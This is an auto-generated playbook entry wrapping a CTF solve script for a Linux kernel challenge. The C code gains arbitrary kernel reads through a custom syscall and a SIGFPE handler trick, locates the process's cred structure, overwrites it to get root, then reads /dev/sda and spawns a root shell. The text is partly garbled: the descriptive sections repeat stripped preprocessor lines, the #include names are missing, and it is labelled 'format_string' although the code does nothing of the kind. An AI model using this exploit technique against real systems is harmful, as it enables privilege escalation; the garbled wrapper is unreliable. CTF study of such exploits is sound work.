# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EB50431236E1ED4D`
> Repository: bysmaks/OzonCTF-2026
> Original path: pwn/ogorodnichek/solve/main.c
> Source: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/pwn/ogorodnichek/solve/main.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** OzonCTF 2026
**Difficulty:** 

## Description

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  include  include  define SYS_OGOROD 1711 define CMD_VSPAHAT_OGOROD 0x1711000 define CMD_POGLYADET_NA_ROSTKI 0x1711002 define CMD_POSEYAT_GRYADKU 0x1711001 define CMD_SOBRAT_UROJAI 0x1711003

## Concept

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  include  include  define SYS_OGOROD 1711 define CMD_VSPAHAT_OGOROD 0x1711000 define CMD_POGLYADET_NA_ROSTKI 0x1711002 define CMD_POSEYAT_GRYADKU 0x1711001 define CMD_SOBRAT_UROJAI 0x1711003

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Phases

### analysis: Review the documented script

define _GNU_SOURCE include  include  include  include  include  include  include  include  include  include  include  include  include  include  define SYS_OGOROD 1711 define CMD_VSPAHAT_OGOROD 0x1711000 define CMD_POGLYADET_NA_ROSTKI 0x1711002 define CMD_POSEYAT_GRYADKU 0x1711001 define CMD_SOBRAT_UROJAI 0x1711003

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define SYS_OGOROD 1711
#define CMD_VSPAHAT_OGOROD 0x1711000
#define CMD_POGLYADET_NA_ROSTKI 0x1711002
#define CMD_POSEYAT_GRYADKU 0x1711001
#define CMD_SOBRAT_UROJAI 0x1711003

uint64_t ret = 0;
uint64_t *res;
typedef struct {
	size_t index;
	void *res;
} view_req_t;

typedef struct {
	size_t index;
	size_t size;
} add_req_t;

void fatal(char *msg) {
	perror(msg);
	exit(1);
}

void set_cpu(int num) {
	cpu_set_t mask;
	CPU_ZERO(&mask);

	CPU_SET(num, &mask);

	if (sched_setaffinity(0, sizeof(mask), &mask) == -1) {
		perror("sched_setaffinity");
		exit(-1);
	}
}

#define SYSCHK(x) ({	    \
	typeof(x) __res = (x);      \
	if (__res == (typeof(x))-1) \
		err(1, "SYSCHK(" #x ")"); \
	__res;		      \
})

void load(uint64_t _r15, uint64_t _r14, uint64_t _r13) {
	ret = (uint64_t)__builtin_return_address(0);
	register uint64_t r13 asm("r13") = _r13;
	register uint64_t r14 asm("r14") = _r14;
	register uint64_t r15 asm("r15") = _r15;

	asm volatile(
		".intel_syntax noprefix\n"
		"mov rax, 0\n"
		"div rax\n"
		".att_syntax prefix\n"
	);
}

void rep(int sig,  siginfo_t *si, void *context) {
	asm volatile(
		"leave\n"
		"leave\n"
		"jmp *%0\n"
		:
		: "r"(ret)
	);
}

void gen_sig() {
	struct sigaction sa_fpe = {0};
	sa_fpe.sa_sigaction = rep;
	sa_fpe.sa_flags = SA_NODEFER;
	sigaction(SIGFPE, &sa_fpe, NULL);
}

uint64_t arb_read64(uint64_t addr) {
	view_req_t view_req = {.index=0x100, .res=res};
	load(0x7ce3aab91271efd8, 0xfffffe0000002f58, addr);
	SYSCHK(syscall(SYS_OGOROD, CMD_POGLYADET_NA_ROSTKI, sizeof(view_req), &view_req));

	return res[0];
}

int main() {
	res = malloc(0x5000);
	add_req_t add_req = {0, 0};
	view_req_t view_req = {.index=0x100, .res=res};
	

	uint64_t cea = 0xfffffe0000002f60;
	SYSCHK(syscall(SYS_OGOROD, CMD_VSPAHAT_OGOROD, 8, &cea));
	gen_sig();
	load(0x7ce3aab91271efd8, 0xfffffe0000002f58, 0xfffffe0000000004);

	SYSCHK(syscall(SYS_OGOROD, CMD_POGLYADET_NA_ROSTKI, sizeof(view_req), &view_req));
	uint64_t kbase = res[0] - 0xe08e00;
	printf("kbase %llx\n", kbase);

	pid_t pid = getpid();
	uint64_t prev;
	uint64_t cur = kbase + 0x1814a40;
	uint64_t my_ts;
	for (;;) {
		prev = arb_read64(cur + 0x458) - 0x458;
		if ( (arb_read64(prev + 0x538) & 0xffffffff)  == pid) {
			my_ts = prev;
			break;
		}
		cur = prev;
	}

	uint64_t my_cred = arb_read64(my_ts + 0x720);
	printf("task_struct %p cred %p\n", my_ts, my_cred);
	load(0x7ce3aab91271efd8, 0xfffffe0000002f58, my_cred -0x50);
	SYSCHK(syscall(SYS_OGOROD, CMD_SOBRAT_UROJAI, 0x100, 0x100));

	fork();

	if (getuid() == 0) {
		system("head /dev/sda");
		system("/bin/sh");
	} 
	sleep(0x1234);
	
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bysmaks/OzonCTF-2026`
- Path: `pwn/ogorodnichek/solve/main.c`
- Commit: `22aac9853fdfd7b15458e4305df45b106a5b70d4`
- URL: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/pwn/ogorodnichek/solve/main.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
